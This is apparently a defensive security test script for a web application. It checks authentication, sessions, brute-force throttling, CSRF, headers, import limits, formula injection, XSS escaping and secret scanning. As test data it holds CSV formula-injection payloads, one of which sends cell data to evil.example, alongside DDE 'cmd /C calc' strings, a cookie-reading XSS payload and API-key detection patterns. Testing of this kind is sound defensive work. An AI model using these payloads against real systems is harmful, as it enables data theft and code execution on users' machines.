// PHASE 3: authentication, sessions, brute force, import abuse, formula injection, headers, secrets, dependencies.
import fs from "node:fs";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { createRequire } from "node:module";
import { APP, Client, Database, fd, HERE, PW, q, resetPasswords, Suite, WORK, XLSX } from "./lib.mjs";

export async function phase3(base, dbPath, S) {
  const t = new Suite("phase3-auth-input");
  const V = S.victim, X = S.attacker;
  const rw = () => new Database(dbPath);
  resetPasswords(dbPath); // earlier phases and first sign-ins changed passwords: back to the shared test password

  // ---------------------------------------------------------------- password storage
  const hashes = q(dbPath, "SELECT email, password_hash h FROM users");
  t.check("Passwords", "every password is a bcrypt hash (never plain text)", hashes.every((x) => /^\$2[aby]\$\d\d\$.{53}$/.test(x.h)), `${hashes.length} users, sample ${hashes[0].h.slice(0, 7)}…`);
  const cost = Number(hashes[0].h.slice(4, 6));
  t.finding("Passwords", "bcrypt work factor is at least 12 (current OWASP guidance)", cost >= 12, `cost = ${cost}`);
  let r = await new Client(base).action("changeOwnPasswordAction", [null, fd({ current: PW, next: "weak" })]);
  const c1 = await Client.login(base, V.emails.csm2);
  for (const bad of ["short1!", "alllowercase1!", "NoNumber!", "NoSpecial1", "password"]) {
    r = await c1.action("changeOwnPasswordAction", [null, fd({ current: PW, next: bad })]);
    t.check("Passwords", `weak password "${bad}" rejected`, !!r.result?.error, JSON.stringify(r.result));
  }
  r = await c1.action("changeOwnPasswordAction", [null, fd({ current: "Wrong@123", next: "Better@2027x" })]);
  t.check("Passwords", "changing password requires the current password", /incorrect/.test(r.result?.error ?? ""), JSON.stringify(r.result));

  // ---------------------------------------------------------------- cookies & sessions
  const raw = await new Client(base).action("loginAction", [null, fd({ email: V.emails.csm1, password: PW })], { page: "/login" });
  const sess = raw.setCookie.find((c) => c.startsWith("retentia_session="));
  t.check("Sessions", "session cookie is HttpOnly + SameSite=Lax + Secure (production build)", /HttpOnly/i.test(sess) && /SameSite=lax/i.test(sess) && /Secure/i.test(sess), sess.replace(/=[0-9a-f]{20,}/, "=<token>"));
  t.check("Sessions", "session token is 256-bit random", /retentia_session=[0-9a-f]{64};/.test(sess), "64 hex chars");
  const tok = /retentia_session=([0-9a-f]+)/.exec(sess)[1];
  const stored = q(dbPath, "SELECT token FROM sessions WHERE token = ?", tok);
  t.finding("Sessions", "session tokens are stored hashed in the database (a DB leak cannot hijack sessions)", stored.length === 0, stored.length ? "stored in plain text: a copy of the database (e.g. a backup) contains live login tokens" : "hashed");
  // idle timeout: age the session 11 minutes in the scratch DB, then use it
  const s2 = await Client.login(base, V.emails.csm1);
  const t2 = /retentia_session=([0-9a-f]+)/.exec(s2.cookie)[1];
  { const d = rw(); d.prepare("UPDATE sessions SET last_activity = ? WHERE token = ?").run(new Date(Date.now() - 11 * 60e3).toISOString(), t2); d.close(); }
  r = await s2.get("/api/accounts/export");
  t.check("Sessions", "session idle > 10 min is rejected and deleted", r.status === 401 && q(dbPath, "SELECT 1 FROM sessions WHERE token = ?", t2).length === 0, `HTTP ${r.status}`);
  const s3 = await Client.login(base, V.emails.csm1);
  const t3 = /retentia_session=([0-9a-f]+)/.exec(s3.cookie)[1];
  { const d = rw(); d.prepare("UPDATE sessions SET last_activity = ? WHERE token = ?").run(new Date(Date.now() - 9 * 60e3).toISOString(), t3); d.close(); }
  r = await s3.get("/api/accounts/export");
  t.check("Sessions", "session idle 9 min is still valid and slides forward", r.status === 200, `HTTP ${r.status}`);
  t.finding("Sessions", "there is an absolute session lifetime (e.g. 12 h) regardless of activity", false, "no: a session kept busy (e.g. a script polling every 5 min) never expires");
  await s3.action("logoutAction", []);
  r = await s3.get("/api/accounts/export");
  t.check("Sessions", "sign-out kills the token server-side (replaying the old cookie fails)", r.status === 401, `HTTP ${r.status}`);
  // password change and other sessions
  const a1 = await Client.login(base, V.emails.director), a2 = await Client.login(base, V.emails.director);
  await a1.action("changeOwnPasswordAction", [null, fd({ current: PW, next: "Changed@2027x" })]);
  r = await a2.get("/api/accounts/export");
  t.finding("Sessions", "changing your password signs out your other sessions (e.g. a stolen laptop)", r.status === 401, `other session after password change: HTTP ${r.status}`);
  { const d = rw(); d.prepare("UPDATE users SET password_hash = (SELECT password_hash FROM users WHERE email = ?) WHERE email = ?").run(V.emails.csm1, V.emails.director); d.close(); }

  // ---------------------------------------------------------------- password reset
  const admin = await Client.login(base, V.emails.admin);
  const victimSess = await Client.login(base, V.emails.csm2);
  r = await admin.action("resetUserPasswordAction", [V.users.csm2, null]);
  const temp = /: (\S+)$/.exec(r.result?.ok ?? "")?.[1];
  t.check("Reset", "admin reset generates a policy-compliant temporary password", !!temp && /[A-Z]/.test(temp) && /\d/.test(temp) && /[^A-Za-z0-9]/.test(temp), `length ${temp?.length}`);
  t.check("Reset", "reset signs the user out everywhere", (await victimSess.get("/api/accounts/export")).status === 401);
  t.check("Reset", "old password stops working", !(await new Client(base).action("loginAction", [null, fd({ email: V.emails.csm2, password: PW })], { page: "/login" })).result?.redirectTo);
  const withTemp = await new Client(base).action("loginAction", [null, fd({ email: V.emails.csm2, password: temp })], { page: "/login" });
  t.finding("Reset", "user must choose a new password after signing in with a temporary one", withTemp.result?.redirectTo !== "/w", `signed straight into ${withTemp.result?.redirectTo}; the temporary password (shown on the admin's screen) stays valid forever`);
  const loginPage = await new Client(base).get("/login");
  t.finding("Reset", "users can reset a forgotten password themselves (e-mail link)", /forgot/i.test(loginPage.text), "no 'Forgot password' flow: every reset needs a Company Admin, or the Super Admin for admins");
  { const d = rw(); d.prepare("UPDATE users SET password_hash = (SELECT password_hash FROM users WHERE email = ?) WHERE email = ?").run(V.emails.csm1, V.emails.csm2); d.close(); }

  // ---------------------------------------------------------------- brute force & enumeration
  const anon = new Client(base);
  let t0 = performance.now(), answered = 0;
  for (let i = 0; i < 100; i++) { const x = await anon.action("loginAction", [null, fd({ email: V.emails.admin, password: `Guess@${i}x` })], { page: "/login" }); if (x.result?.error) answered++; }
  const took = performance.now() - t0;
  const after = await anon.action("loginAction", [null, fd({ email: V.emails.admin, password: PW })], { page: "/login" });
  t.finding("Brute force", "repeated wrong passwords are throttled or the account is locked", !after.result?.redirectTo || took > 100 * 500, `100 wrong guesses answered in ${(took / 1000).toFixed(1)} s (${(took / 100).toFixed(0)} ms each, one client), then the right password still signed in immediately; ~${Math.round(86400000 / (took / 100)).toLocaleString("en-US")} guesses/day from one machine`);
  const auditLogins = q(dbPath, "SELECT COUNT(*) n FROM audit_log WHERE action LIKE '%login%' OR action LIKE '%sign%'")[0].n;
  t.finding("Brute force", "failed and successful sign-ins are recorded somewhere an admin can see", auditLogins > 0, `${auditLogins} sign-in entries in the audit log after 100+ attempts`);
  const clearLocks = () => { const d = rw(); d.prepare("DELETE FROM login_attempts").run(); d.close(); }; // test reset: lift the locks the brute-force test caused
  clearLocks();
  const time = async (email) => { clearLocks(); const s = performance.now(); await anon.action("loginAction", [null, fd({ email, password: "Wrong@123x" })], { page: "/login" }); return performance.now() - s; };
  let ex = 0, nx = 0;
  for (let i = 0; i < 10; i++) { ex += await time(V.emails.admin); nx += await time(`nobody${i}@brightwave.demo`); }
  t.finding("Brute force", "response time does not reveal whether an e-mail has an account", Math.abs(ex - nx) / 10 < 15, `registered e-mail ${(ex / 10).toFixed(0)} ms vs unknown ${(nx / 10).toFixed(0)} ms (bcrypt only runs for real users)`);
  clearLocks();

  // ---------------------------------------------------------------- CSRF & headers
  r = await new Client(base, admin.cookie).action("recalcAllAction", [null], { origin: "https://evil.example" });
  t.check("CSRF", "server action from a foreign Origin is rejected", r.status >= 400 && !r.result?.ok, `HTTP ${r.status}`);
  r = await new Client(base, admin.cookie).action("recalcAllAction", [null], { origin: "null" });
  t.check("CSRF", "server action with Origin: null is rejected", r.status >= 400 && !r.result?.ok, `HTTP ${r.status}`);
  const h = (await new Client(base).get("/login")).headers;
  const want = { "content-security-policy": "blocks injected scripts", "x-frame-options": "blocks click-jacking in an iframe", "strict-transport-security": "forces HTTPS", "referrer-policy": "stops URLs leaking to other sites", "x-content-type-options": "stops MIME sniffing", "permissions-policy": "disables camera/mic etc." };
  for (const [k, why] of Object.entries(want)) t.finding("Headers", `response header ${k} is set (${why})`, !!h.get(k), h.get(k) ?? "missing");
  t.finding("Headers", "X-Powered-By header is hidden", !h.get("x-powered-by"), h.get("x-powered-by") ?? "hidden");

  // ---------------------------------------------------------------- import abuse (server side)
  const A = await Client.login(base, X.emails.admin);
  r = await A.action("importAccountsAction", [{ fileName: "too-many.csv", blankClears: false, rows: Array.from({ length: 50001 }, (_, i) => ({ name: `R${i}`, metrics: {} })) }]);
  t.check("Import", "more than 50,000 rows is refused", /Too many rows/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  const big = "x".repeat(21 * 1024 * 1024);
  r = await A.action("importAccountsAction", [{ fileName: "big.csv", blankClears: false, rows: [{ name: big, metrics: {} }] }]).catch((e) => ({ status: 0, result: { error: e.message } }));
  t.check("Import", "request body over 20 MB is refused before it reaches the import code", r.status >= 400 || !!r.result?.error, `HTTP ${r.status} ${JSON.stringify(r.result)?.slice(0, 100)}`);
  r = await A.action("importAccountsAction", [{ fileName: "long.csv", blankClears: false, rows: [{ name: "L".repeat(100000), metrics: {} }] }]);
  t.finding("Import", "absurdly long values (100,000-character account name) are refused", !(r.result?.created > 0), JSON.stringify(r.result));
  { const ex = await A.get("/api/accounts/export"); const dg = await A.get("/api/digest/export");
    t.finding("Import", "one over-long account name does not break the company's Excel exports", ex.status === 200 && dg.status === 200, `accounts export HTTP ${ex.status}, digest export HTTP ${dg.status} (Excel cells max 32,767 characters: "Text length must not exceed 32767 characters")`);
    const longId = q(dbPath, "SELECT id FROM accounts WHERE length(name) > 32767")[0]?.id; if (longId) await A.action("deleteAccountAction", [longId]); }
  const M = X.metrics;
  r = await A.action("importAccountsAction", [{ fileName: "malformed.csv", blankClears: false, rows: [
    { name: "", metrics: {} },
    { name: "Bad Date Co", renewal: "31/02/2027", metrics: {} },
    { name: "Bad Number Co", metrics: { [M.adoption]: { v: "lots" } } },
    { name: "Bad Pick Co", metrics: { [M.sentiment]: { v: "Ecstatic" } } },
    { name: "Bad Bool Co", metrics: { [M.sponsor]: { v: "Maybe" } } },
    { name: "Unknown Owner Co", ownerId: 999999, metrics: {} },
    { name: "Good Row Co", metrics: { [M.adoption]: { v: 70 } } },
  ] }]);
  const errs = r.result?.errors ?? [];
  t.check("Import", "malformed rows are reported row-by-row and good rows still import", errs.length >= 5 && q(dbPath, "SELECT 1 FROM accounts WHERE name = 'Good Row Co'").length === 1, errs.join(" | ").slice(0, 400));
  const half = q(dbPath, "SELECT name FROM accounts WHERE name IN ('Bad Number Co','Bad Pick Co','Bad Bool Co')").map((x) => x.name);
  t.finding("Import", "a row with an invalid metric value is skipped as a whole (not half-imported)", half.length === 0, half.length ? `created anyway without the bad value: ${half.join(", ")}` : "none created");

  // ---------------------------------------------------------------- formula injection
  const payloads = ["=HYPERLINK(\"http://evil.example/?x=\"&A1,\"Open\")", "+1+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)*cmd|' /C calc'!A0", "\t=1+1", "=1+1"];
  r = await A.action("importAccountsAction", [{ fileName: "formula.csv", blankClears: false, rows: payloads.map((p) => ({ name: p, metrics: { [M.adoption]: { v: 10 } } })) }]);
  t.finding("Formula", "import refuses or neutralises cells starting with = + - @ (stored as typed)", (r.result?.created ?? 0) === 0, `${r.result?.created} formula-looking account names imported verbatim`);
  // names typed before the import check existed must still export safely: add them directly, as older data
  { const d = rw(); for (const p of payloads) d.prepare("INSERT OR IGNORE INTO accounts (tenant_id, name) VALUES (?, ?)").run(X.tenantId, p); d.close(); }
  const csv = (await A.get("/api/digest/export?format=csv")).text;
  const live = payloads.filter((p) => csv.split(/\r?\n/).some((line) => line.split(",").some((cell) => cell.replace(/^"|"$/g, "").replace(/""/g, "\"") === p)));
  t.finding("Formula", "digest .csv export escapes formula cells (prefix with ')", live.length === 0, `${live.length} of ${payloads.length} payloads appear as live formulas in the CSV, e.g. ${JSON.stringify(live[0])}`);
  const xb = (await A.get("/api/accounts/export")).body;
  const ws = XLSX.read(xb).Sheets.Accounts;
  const cells = Object.entries(ws).filter(([k, c]) => !k.startsWith("!") && payloads.includes(c.v));
  t.check("Formula", ".xlsx exports store formula-looking text as plain text cells (Excel will not run them)", cells.length > 0 && cells.every(([, c]) => c.t === "s" && !c.f), `${cells.length} cells, types ${[...new Set(cells.map(([, c]) => c.t))].join(",")}`);
  const xd = XLSX.read((await A.get("/api/digest/export")).body);
  const dcells = xd.SheetNames.flatMap((n) => Object.entries(xd.Sheets[n]).filter(([k, c]) => !k.startsWith("!") && payloads.includes(c.v)));
  t.check("Formula", "digest .xlsx export stores them as plain text", dcells.every(([, c]) => c.t === "s" && !c.f), `${dcells.length} cells`);
  const page = (await A.get("/w/accounts")).text;
  t.check("XSS", "account names render escaped in the UI", !/<img src=x onerror/i.test(page));
  r = await A.action("saveAccountAction", [null, null, fd({ name: "<img src=x onerror=alert(document.cookie)>" })]);
  const pg2 = (await A.get("/w/accounts?q=img")).text;
  t.check("XSS", "stored HTML/script in an account name is escaped on the Accounts page", !/<img src=x onerror=alert/.test(pg2) && /&lt;img src=x/.test(pg2), `HTTP page length ${pg2.length}`);

  // ---------------------------------------------------------------- import UI with bad files (real browser)
  try {
    const req = createRequire(path.join(APP, "package.json"));
    const { chromium } = req("playwright");
    const browser = await chromium.launch();
    const ctx = await browser.newContext();
    const tok = /retentia_session=([0-9a-f]+)/.exec(A.cookie)[1];
    await ctx.addCookies([{ name: "retentia_session", value: tok, url: base }, { name: "retentia_signed_in", value: "1", url: base }]);
    const p = await ctx.newPage();
    const dir = path.join(WORK, "files"); fs.mkdirSync(dir, { recursive: true });
    const files = {
      "photo-renamed.csv": Buffer.from("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489", "hex"),
      "empty.csv": Buffer.alloc(0),
      "program.exe.xlsx": Buffer.concat([Buffer.from("MZ"), Buffer.alloc(4096, 0x90)]),
      "header-only.csv": Buffer.from("Account Name,Adoption\n"),
      "huge-60mb.csv": Buffer.from("Account Name,Adoption\n" + Array.from({ length: 900000 }, (_, i) => `Huge Co ${i},${i % 100}`).join("\n").padEnd(60 * 1024 * 1024, " ")),
    };
    for (const [name, buf] of Object.entries(files)) {
      const f = path.join(dir, name); fs.writeFileSync(f, buf);
      await p.goto(base + "/w/admin/import");
      const s0 = Date.now();
      await p.setInputFiles('input[type="file"]', f);
      const outcome = p.locator("p.text-rose-600, p.muted:has-text('data row')").first();
      await outcome.waitFor({ timeout: 120000 }).catch(() => {});
      const said = (await outcome.innerText().catch(() => "(nothing shown)")).replace(/\s+/g, " ");
      const refused = /Could not read|too large|not supported|no data/i.test(said);
      t.finding("Import UI", `upload "${name}" (${(buf.length / 1048576).toFixed(1)} MB) is refused with a clear message`, refused, `${((Date.now() - s0) / 1000).toFixed(1)} s in the browser; the page says: "${said.slice(0, 160)}"`);
    }
    await browser.close();
  } catch (e) { t.check("Import UI", "browser-based import tests ran", false, e.message.slice(0, 200)); }

  // ---------------------------------------------------------------- secrets in code
  const roots = ["app", "lib", "components", "scripts", "docs/tools", "docs/samples", "proxy.ts", "next.config.ts", "package.json"].map((x) => path.join(APP, x));
  const hits = [];
  // not secrets: URL paths ("/set-password"), SQL column types, a random value built at run time ("Init-" + randomBytes),
  // and a required environment variable whose only fallback is an error message
  const notASecret = (l) => /(password|passwd|pwd)\w*\s*[:=]\s*["'`](\/|INTEGER|TEXT)/i.test(l) || /["'`][^"'`]{2,10}["'`]\s*\+\s*crypto\.randomBytes/.test(l) || /\?\?\s*\(\(\)\s*=>\s*\{\s*throw new Error\(/.test(l); // "...?? throw: set it in the environment"
  const walk = (p) => { if (!fs.existsSync(p)) return; const st = fs.statSync(p); if (st.isDirectory()) { for (const f of fs.readdirSync(p)) if (f !== "node_modules") walk(path.join(p, f)); } else if (/\.(m?[jt]sx?|cjs|json|sql|env|ps1)$/.test(p)) {
    const lines = fs.readFileSync(p, "utf8").split("\n");
    lines.forEach((l, i) => { if (/(sk-[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{30,}|-----BEGIN [A-Z ]*PRIVATE KEY|xox[bp]-|AIza[0-9A-Za-z_-]{30,})/.test(l)) hits.push(`${path.relative(APP, p)}:${i + 1} API-key-like string`);
      else if (/(password|passwd|pwd)\s*[:=]\s*["'`][^"'`]{6,}["'`]|PASSWORD\s*=\s*.*["'`][^"'`]{6,}["'`]|"[A-Z][a-z]+@20\d\d[a-z]?"/.test(l) && !/placeholder|label|policy|type=|Password must|PUBLISHED_PASSWORDS/i.test(l) && !notASecret(l)) hits.push(`${path.relative(APP, p)}:${i + 1} ${l.trim().slice(0, 110)}`); });
  } };
  roots.forEach(walk);
  const envFiles = fs.readdirSync(APP).filter((f) => f.startsWith(".env"));
  t.check("Secrets", "no API keys, tokens or private keys in the source", !hits.some((h) => /API-key/.test(h)), `${hits.filter((h) => /API-key/.test(h)).length} key-like strings`);
  t.finding("Secrets", "no hard-coded passwords in the source", hits.length === 0, `${hits.length} hard-coded password lines, e.g.\n  ${hits.slice(0, 8).join("\n  ")}`);
  t.check("Secrets", "no .env files with secrets next to the app", envFiles.length === 0, envFiles.join(", ") || "none");
  const git = fs.existsSync(path.join(APP, ".git")) || fs.existsSync(path.join(APP, "..", ".git"));
  t.finding("Secrets", "code is under version control (git) so history can be audited and changes rolled back", git, git ? "git repo found" : "no git repository: there is no history to scan, and no way to roll back a bad change");
  const liveSa = (() => { try { const d = new Database(path.join(APP, "data", "retentia.db"), { readonly: true, fileMustExist: true }); const rows = d.prepare("SELECT email, password_hash h, is_super_admin s FROM users").all(); d.close(); return rows; } catch { return []; } })();
  const req2 = createRequire(path.join(APP, "package.json")); const bc = req2("bcryptjs");
  const defaults = liveSa.filter((u) => ["ChangeMe@2026", "Demo@2026"].some((pw) => bc.compareSync(pw, u.h)));
  t.finding("Secrets", "no account in the LIVE database still uses a published default password (read-only check)", defaults.length === 0, `${defaults.length} of ${liveSa.length} live accounts use ChangeMe@2026 or Demo@2026 (both printed in README/docs)${defaults.some((u) => u.s) ? ", INCLUDING THE SUPER ADMIN" : ""}: ${defaults.map((u) => u.email.replace(/^(.).*@/, "$1***@")).join(", ")}`);

  // ---------------------------------------------------------------- dependency audit
  try {
    const npm = path.join(path.dirname(process.execPath), "node_modules", "npm", "bin", "npm-cli.js");
    let out;
    try { out = execFileSync(process.execPath, [npm, "audit", "--json"], { cwd: APP, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"], timeout: 120000 }); } catch (e) { out = e.stdout; }
    fs.writeFileSync(path.join(HERE, "results", "npm-audit.json"), out);
    const a = JSON.parse(out);
    const v = a.metadata?.vulnerabilities ?? {};
    const list = Object.values(a.vulnerabilities ?? {}).map((x) => `${x.name} (${x.severity}${x.isDirect ? ", direct" : ""}${x.fixAvailable ? ", fix available" : ""})`);
    t.finding("Dependencies", "npm audit: no high or critical vulnerabilities", !(v.high || v.critical), `critical ${v.critical ?? 0}, high ${v.high ?? 0}, moderate ${v.moderate ?? 0}, low ${v.low ?? 0}: ${list.join("; ").slice(0, 300)}`);
  } catch (e) { t.check("Dependencies", "npm audit ran", false, e.message.slice(0, 200)); }
  return t.save();
}
